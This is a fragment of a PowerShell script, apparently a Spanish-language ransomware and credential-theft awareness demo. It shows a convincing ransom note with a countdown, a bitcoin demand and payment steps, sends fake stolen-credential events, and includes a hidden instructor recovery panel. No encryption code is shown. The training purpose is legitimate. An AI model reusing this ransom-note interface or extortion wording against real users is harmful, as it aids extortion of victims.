}


function Show-InstructorRecoveryPanel {
    param([System.Windows.Forms.Form]$OwnerForm)

    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    $panel = New-Object System.Windows.Forms.Form
    $panel.Text = "Operator Recovery"
    $panel.Size = New-Object System.Drawing.Size(460,260)
    $panel.StartPosition = "CenterParent"
    $panel.FormBorderStyle = "FixedDialog"
    $panel.MaximizeBox = $false
    $panel.MinimizeBox = $false
    $panel.BackColor = [System.Drawing.Color]::FromArgb(18,18,22)
    $panel.ForeColor = [System.Drawing.Color]::White
    $panel.TopMost = $true

    $title = New-Object System.Windows.Forms.Label
    $title.Text = "Panel de recuperacion"
    $title.Location = New-Object System.Drawing.Point(24,22)
    $title.Size = New-Object System.Drawing.Size(410,28)
    $title.Font = New-Object System.Drawing.Font("Segoe UI",15,[System.Drawing.FontStyle]::Bold)
    $title.ForeColor = [System.Drawing.Color]::White
    $panel.Controls.Add($title)

    $info = New-Object System.Windows.Forms.Label
    $info.Text = "Acciones locales para restaurar la maqueta."
    $info.Location = New-Object System.Drawing.Point(26,58)
    $info.Size = New-Object System.Drawing.Size(390,24)
    $info.Font = New-Object System.Drawing.Font("Segoe UI",9)
    $info.ForeColor = [System.Drawing.Color]::LightGray
    $panel.Controls.Add($info)

    $status = New-Object System.Windows.Forms.Label
    $status.Text = "Listo."
    $status.Location = New-Object System.Drawing.Point(26,190)
    $status.Size = New-Object System.Drawing.Size(400,22)
    $status.Font = New-Object System.Drawing.Font("Segoe UI",9)
    $status.ForeColor = [System.Drawing.Color]::LightGray
    $panel.Controls.Add($status)

    $btnRestore = New-Object System.Windows.Forms.Button
    $btnRestore.Text = "Restaurar y limpiar demo completa"
    $btnRestore.Location = New-Object System.Drawing.Point(28,96)
    $btnRestore.Size = New-Object System.Drawing.Size(390,34)
    $btnRestore.BackColor = [System.Drawing.Color]::FromArgb(145,0,0)
    $btnRestore.ForeColor = [System.Drawing.Color]::White
    $btnRestore.FlatStyle = "Flat"
    $btnRestore.Add_Click({
        $demoDir = Initialize-ClickFishDemoDir
        $wallpaperRestored = Restore-OriginalWallpaper -DemoDir $demoDir
        $cleanup = Clear-ClickFishPreparedScenario -DemoDir $demoDir
        Remove-ClickFishEncryptedIcon
        $status.Text = "Demo limpiada: originales $($cleanup.DeletedOriginals) | .encrypted $($cleanup.DeletedEncrypted) | carpetas $($cleanup.DeletedFolders) | wallpaper $wallpaperRestored | icono restaurado"
    })
    $panel.Controls.Add($btnRestore)

    $btnDelete = New-Object System.Windows.Forms.Button
    $btnDelete.Text = "Borrar solo copias .encrypted"
    $btnDelete.Location = New-Object System.Drawing.Point(28,140)
    $btnDelete.Size = New-Object System.Drawing.Size(390,34)
    $btnDelete.BackColor = [System.Drawing.Color]::FromArgb(45,45,55)
    $btnDelete.ForeColor = [System.Drawing.Color]::White
    $btnDelete.FlatStyle = "Flat"
    $btnDelete.Add_Click({
        $d = Remove-DemoEncryptedCopies
        Remove-ClickFishEncryptedIcon
        $status.Text = "Copias .encrypted eliminadas: $d | Icono restaurado"
    })
    $panel.Controls.Add($btnDelete)

    [void]$panel.ShowDialog($OwnerForm)
}

function Show-RansomwareWindow {
    param(
        [string]$AttackerIP = "127.0.0.1",
        [int]$AttackerPort = 4444
    )

    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    $paymentId = "$env:COMPUTERNAME-$(Get-Random -Minimum 100000 -Maximum 999999)"
    $deadline = (Get-Date).AddHours(72)

    $form = New-Object System.Windows.Forms.Form
    $form.Text = "RECOVERY LOCKER"
    $form.Size = New-Object System.Drawing.Size(860,620)
    $form.StartPosition = "CenterScreen"
    $form.FormBorderStyle = "FixedDialog"
    $form.MaximizeBox = $false
    $form.MinimizeBox = $false
    $form.BackColor = [System.Drawing.Color]::FromArgb(7,7,9)
    $form.ForeColor = [System.Drawing.Color]::White
    $form.TopMost = $true
    $form.KeyPreview = $true

    $header = New-Object System.Windows.Forms.Panel
    $header.Location = New-Object System.Drawing.Point(0,0)
    $header.Size = New-Object System.Drawing.Size(860,86)
    $header.BackColor = [System.Drawing.Color]::FromArgb(145,0,0)
    $form.Controls.Add($header)

    $title = New-Object System.Windows.Forms.Label
    $title.Text = "SUS ARCHIVOS HAN SIDO CIFRADOS"
    $title.Location = New-Object System.Drawing.Point(28,18)
    $title.Size = New-Object System.Drawing.Size(790,38)
    $title.Font = New-Object System.Drawing.Font("Segoe UI",22,[System.Drawing.FontStyle]::Bold)
    $title.ForeColor = [System.Drawing.Color]::White
    $header.Controls.Add($title)

    $sub = New-Object System.Windows.Forms.Label
    $sub.Text = "No cierre esta ventana. La recuperacion requiere verificacion de pago."
    $sub.Location = New-Object System.Drawing.Point(32,56)
    $sub.Size = New-Object System.Drawing.Size(790,18)
    $sub.Font = New-Object System.Drawing.Font("Segoe UI",9)
    $sub.ForeColor = [System.Drawing.Color]::White
    $header.Controls.Add($sub)

    $main = New-Object System.Windows.Forms.Panel
    $main.Location = New-Object System.Drawing.Point(24,112)
    $main.Size = New-Object System.Drawing.Size(510,380)
    $main.BackColor = [System.Drawing.Color]::FromArgb(20,20,24)
    $form.Controls.Add($main)

    $msg = New-Object System.Windows.Forms.Label
    $msg.Text = "Documentos, imágenes y archivos de trabajo han quedado bloqueados.`r`n`r`nArchivos afectados: $((Get-ChildItem (Get-DemoTargetDirs) -Recurse -Force -Filter '*.encrypted' -ErrorAction SilentlyContinue).Count)`r`nIdentificador: $paymentId`r`n`r`nCualquier intento de modificar los archivos puede provocar pérdida permanente."
    $msg.Location = New-Object System.Drawing.Point(24,24)
    $msg.Size = New-Object System.Drawing.Size(460,118)
    $msg.Font = New-Object System.Drawing.Font("Segoe UI",10)
    $msg.ForeColor = [System.Drawing.Color]::White
    $main.Controls.Add($msg)

    $console = New-Object System.Windows.Forms.TextBox
    $console.Multiline = $true
    $console.ReadOnly = $true
    $console.BorderStyle = "None"
    $console.Location = New-Object System.Drawing.Point(24,158)
    $console.Size = New-Object System.Drawing.Size(460,188)
    $console.BackColor = [System.Drawing.Color]::FromArgb(3,3,5)
    $console.ForeColor = [System.Drawing.Color]::White
    $console.Font = New-Object System.Drawing.Font("Consolas",9)
    $console.Text = "IMPORTE: 0.5 BTC`r`nDIRECCION: 1A2b3C4d5E6f7G8h9i0j`r`nCONTACTO: recovery-support@onionmail.local`r`n`r`n1. Envie el pago a la direccion indicada.`r`n2. Envie el ID de pago al contacto indicado.`r`n3. Espere la clave de descifrado."
    $main.Controls.Add($console)

    $side = New-Object System.Windows.Forms.Panel
    $side.Location = New-Object System.Drawing.Point(555,112)
    $side.Size = New-Object System.Drawing.Size(280,380)
    $side.BackColor = [System.Drawing.Color]::FromArgb(45,6,6)
    $form.Controls.Add($side)

    $timeTitle = New-Object System.Windows.Forms.Label
    $timeTitle.Text = "TIEMPO RESTANTE"
    $timeTitle.Location = New-Object System.Drawing.Point(28,30)
    $timeTitle.Size = New-Object System.Drawing.Size(230,24)
    $timeTitle.Font = New-Object System.Drawing.Font("Segoe UI",11,[System.Drawing.FontStyle]::Bold)
    $timeTitle.ForeColor = [System.Drawing.Color]::White
    $side.Controls.Add($timeTitle)

    $timeLabel = New-Object System.Windows.Forms.Label
    $timeLabel.Text = "72:00:00"
    $timeLabel.Location = New-Object System.Drawing.Point(28,66)
    $timeLabel.Size = New-Object System.Drawing.Size(230,45)
    $timeLabel.Font = New-Object System.Drawing.Font("Consolas",22,[System.Drawing.FontStyle]::Bold)
    $timeLabel.ForeColor = [System.Drawing.Color]::FromArgb(255,80,80)
    $side.Controls.Add($timeLabel)

    $pay = New-Object System.Windows.Forms.Button
    $pay.Text = "HE REALIZADO EL PAGO"
    $pay.Location = New-Object System.Drawing.Point(28,148)
    $pay.Size = New-Object System.Drawing.Size(224,42)
    $pay.BackColor = [System.Drawing.Color]::FromArgb(155,0,0)
    $pay.ForeColor = [System.Drawing.Color]::White
    $pay.FlatStyle = "Flat"
    $pay.Font = New-Object System.Drawing.Font("Segoe UI",9,[System.Drawing.FontStyle]::Bold)
    $pay.Add_Click({
        Send-LabEvent -Type "payment_attempt" -Severity "medium" -Data @{
            payment_id = $paymentId
            timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        }
        $verify = New-Object System.Windows.Forms.Form
        $verify.Text = "Verificacion de transaccion"
        $verify.Size = New-Object System.Drawing.Size(430,190)
        $verify.StartPosition = "CenterParent"
        $verify.FormBorderStyle = "FixedDialog"
        $verify.MaximizeBox = $false
        $verify.MinimizeBox = $false
        $verify.BackColor = [System.Drawing.Color]::FromArgb(12,12,16)
        $verify.ForeColor = [System.Drawing.Color]::White
        $v = New-Object System.Windows.Forms.Label
        $v.Text = "Verificando transaccion en la red...`r`nEstado: pendiente de confirmaciones."
        $v.Location = New-Object System.Drawing.Point(28,28)
        $v.Size = New-Object System.Drawing.Size(360,54)
        $v.Font = New-Object System.Drawing.Font("Segoe UI",10)
        $v.ForeColor = [System.Drawing.Color]::White
        $verify.Controls.Add($v)
        $ok = New-Object System.Windows.Forms.Button
        $ok.Text = "Cerrar"
        $ok.Location = New-Object System.Drawing.Point(285,100)
        $ok.Size = New-Object System.Drawing.Size(100,30)
        $ok.Add_Click({ $verify.Close() })
        $verify.Controls.Add($ok)
        [void]$verify.ShowDialog($form)
    })
    $side.Controls.Add($pay)

    $copy = New-Object System.Windows.Forms.Button
    $copy.Text = "COPIAR ID"
    $copy.Location = New-Object System.Drawing.Point(28,206)
    $copy.Size = New-Object System.Drawing.Size(224,36)
    $copy.BackColor = [System.Drawing.Color]::FromArgb(45,45,52)
    $copy.ForeColor = [System.Drawing.Color]::White
    $copy.FlatStyle = "Flat"
    $copy.Add_Click({ [System.Windows.Forms.Clipboard]::SetText($paymentId) })
    $side.Controls.Add($copy)

    $hint = New-Object System.Windows.Forms.Label
    $hint.Text = "Canal de recuperacion: bloqueado`r`nClave: no disponible"
    $hint.Location = New-Object System.Drawing.Point(28,280)
    $hint.Size = New-Object System.Drawing.Size(224,50)
    $hint.Font = New-Object System.Drawing.Font("Segoe UI",9)
    $hint.ForeColor = [System.Drawing.Color]::FromArgb(190,190,190)
    $side.Controls.Add($hint)

    $secret = New-Object System.Windows.Forms.Button
    $secret.Text = ""
    $secret.Location = New-Object System.Drawing.Point(822,548)
    $secret.Size = New-Object System.Drawing.Size(18,18)
    $secret.BackColor = [System.Drawing.Color]::FromArgb(7,7,9)
    $secret.FlatStyle = "Flat"
    $secret.FlatAppearance.BorderSize = 0
    $secret.TabStop = $false
    $secret.Add_Click({ Show-InstructorRecoveryPanel -OwnerForm $form })
    $form.Controls.Add($secret)

    $closeButton = New-Object System.Windows.Forms.Button
    $closeButton.Text = "Cerrar demostracion"
    $closeButton.Location = New-Object System.Drawing.Point(620,548)
    $closeButton.Size = New-Object System.Drawing.Size(150,32)
    $closeButton.BackColor = [System.Drawing.Color]::FromArgb(45,45,52)
    $closeButton.ForeColor = [System.Drawing.Color]::White
    $closeButton.FlatStyle = "Flat"
    $closeButton.Add_Click({ $form.Close() })
    $form.Controls.Add($closeButton)

    $form.Add_FormClosed({
        try {
            $demoDir = Initialize-ClickFishDemoDir
            Restore-OriginalWallpaper -DemoDir $demoDir | Out-Null
            Clear-ClickFishPreparedScenario -DemoDir $demoDir | Out-Null
        }
        catch {
            Send-LabEvent -Type "demo_cleanup_error" -Severity "medium" -Data @{
                error = $_.Exception.Message
                timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
            }
        }
        try { Remove-ClickFishEncryptedIcon } catch {
            Send-LabEvent -Type "icon_remove_error" -Severity "low" -Data @{ error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    })

    $form.Add_KeyDown({
        param($sender, $e)
        if (($e.Control -and $e.Shift -and $e.KeyCode -eq [System.Windows.Forms.Keys]::D) -or ($e.Alt -and $e.Shift -and $e.KeyCode -eq [System.Windows.Forms.Keys]::R)) {
            Show-InstructorRecoveryPanel -OwnerForm $form
        }
    })

    $timer = New-Object System.Windows.Forms.Timer
    $timer.Interval = 1000
    $timer.Add_Tick({
        $remaining = $deadline - (Get-Date)
        if ($remaining.TotalSeconds -lt 0) { $remaining = [TimeSpan]::Zero }
        $timeLabel.Text = "{0:00}:{1:00}:{2:00}" -f [Math]::Floor($remaining.TotalHours), $remaining.Minutes, $remaining.Seconds
    })
    $timer.Start()

    Send-LabEvent -Type "ransomware_window_shown" -Severity "critical" -Data @{
        payment_id = $paymentId
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }

    [void]$form.ShowDialog()
}

function Send-FakeCredentialExposure {
    $fakeCreds = @(
        @{ source="Chrome"; url="https://mail.empresa.local"; username="$env:USERNAME@empresa.local"; password="Invierno2026!"; confidence="Alta" },
        @{ source="Edge"; url="https://vpn.empresa.local"; username="$env:USERNAME"; password="VPN-Acceso-2026"; confidence="Alta" },
        @{ source="Firefox"; url="https://erp.empresa.local"; username="contabilidad"; password="Conta#2026"; confidence="Media" },
        @{ source="WiFi"; url="CORP-GUEST"; username="perfil guardado"; password="ClienteDemo-2026"; confidence="Media" },
        @{ source="Correo"; url="imap.empresa.local"; username="$env:USERNAME@empresa.local"; password="DemoMail!2026"; confidence="Alta" }
    )
    Send-LabEvent -Type "credentials_exposed" -Severity "critical" -Data @{
        count = $fakeCreds.Count
        credentials = $fakeCreds
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }
}

function Start-ClickFishDemo {
    param(
        [string]$AttackerIP = "127.0.0.1",
        [int]$AttackerPort = 4444
    )

    Send-LabEvent -Type "demo_start" -Severity "critical" -Data @{
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        user = $env:USERNAME
        computer = $env:COMPUTERNAME
        scope = "laboratorio local"
    }

    Send-FakeCredentialExposure

    Send-LabEvent -Type "persistence_simulated" -Severity "critical" -Data @{
        method = "HKCU Run / Scheduled Task"
        status = "blocked in safe demo"
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }

    Send-LabEvent -Type "screen_capture_simulated" -Severity "high" -Data @{
        status = "visual-only"
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }

    Start-RansomwareInMemory -AttackerIP $AttackerIP -AttackerPort $AttackerPort

    Send-LabEvent -Type "demo_complete" -Severity "critical" -Data @{
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }
}



# Ejecucion principal segura: usa la primera funcion Start-ClickFishDemo definida arriba.
if ($MyInvocation.InvocationName -eq $MyInvocation.MyCommand.Name) {
    $AttackerIP = $args[0]
    $AttackerPort = $args[1]
    if (-not $AttackerIP) { $AttackerIP = "127.0.0.1" }
    if (-not $AttackerPort) { $AttackerPort = 4444 }
    Start-ClickFishDemo -AttackerIP $AttackerIP -AttackerPort $AttackerPort
}
